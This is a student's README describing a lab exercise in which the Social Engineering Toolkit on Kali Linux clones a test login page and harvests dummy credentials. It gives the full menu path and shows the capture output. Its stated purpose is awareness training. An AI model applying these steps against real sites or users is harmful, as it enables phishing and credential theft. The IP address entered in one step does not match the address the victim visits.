
# 🎯 Credential Harvesting Simulation with Social Engineering Toolkit (SET)

This project demonstrates a simulated phishing attack using the Social Engineering Toolkit (SET) on Kali Linux. The goal is to educate and raise awareness about credential harvesting techniques commonly used in real-world social engineering attacks.

> ⚠️ **Disclaimer:** This simulation was performed in a controlled, virtual lab environment for ethical and educational purposes only. No real users or networks were targeted.

---

## 🧰 Tools Used

- **Kali Linux** (Attacker Machine)
- **SET (Social Engineering Toolkit)**
- **Apache Web Server** (for hosting the cloned site)
- **Chromium Browser**
- **Windows 10 VM** (Victim Machine)
- **Bridged Adapter Network Setup** (via VirtualBox or VMware)

---

## 🛠️ Steps Executed

1. **Launched SET:**
   ```bash
   sudo setoolkit
   ```

2. **Accepted Terms:**
   - Typed `y` to continue

3. **Selected Attack Type:**
   ```
   1) Social-Engineering Attacks
   ```

4. **Selected Attack Vector:**
   ```
   2) Website Attack Vectors
   ```

5. **Chose Credential Harvester Method:**
   ```
   3) Credential Harvester Attack Method
   ```

6. **Selected Site Cloner Option:**
   ```
   2) Site Cloner
   ```

7. **Entered Kali IP Address (Bridged):**
   ```
   192.168.1.100
   ```

8. **Cloned a Test Login Page:**
   ```
   http://testphp.vulnweb.com/login.php
   ```

9. **Victim Visited the Phishing Page:**
   ```
   http://10.0.128.16
   ```

10. **Entered Dummy Credentials:**
    ```
    Username: testuser
    Password: pass123
    ```

11. **SET Captured the Credentials:**
    ```
    [*] WE GOT A HIT! Printing results:
    USERNAME: testuser
    PASSWORD: pass123
    ```

12. **Verified Files in Apache Web Root:**
    ```bash
    cd /var/www/html
    ls
    ```
---

## 📚 Learning Outcomes

- Understood how phishing attacks are conducted using SET
- Gained experience with Apache web hosting in Kali
- Simulated real-world attacker behavior for credential harvesting
- Highlighted the importance of user awareness and phishing defense

---

## ⚖️ Ethical Notice

This simulation was conducted exclusively in an isolated virtual lab environment using virtual machines. No real data, systems, or users were harmed. All actions comply with ethical cybersecurity practices.

---

## 🧑‍💻 Author

**Krathan Shetty**  
Cybersecurity Student | BCA in Cybersecurity  
[LinkedIn](https://www.linkedin.com/in/shettykrathan)  
[GitHub](https://github.com/shettykrathan)

---

## 🔐 License

This project is open for educational use. Refrain from using any of these techniques outside a controlled lab environment without prior authorization.
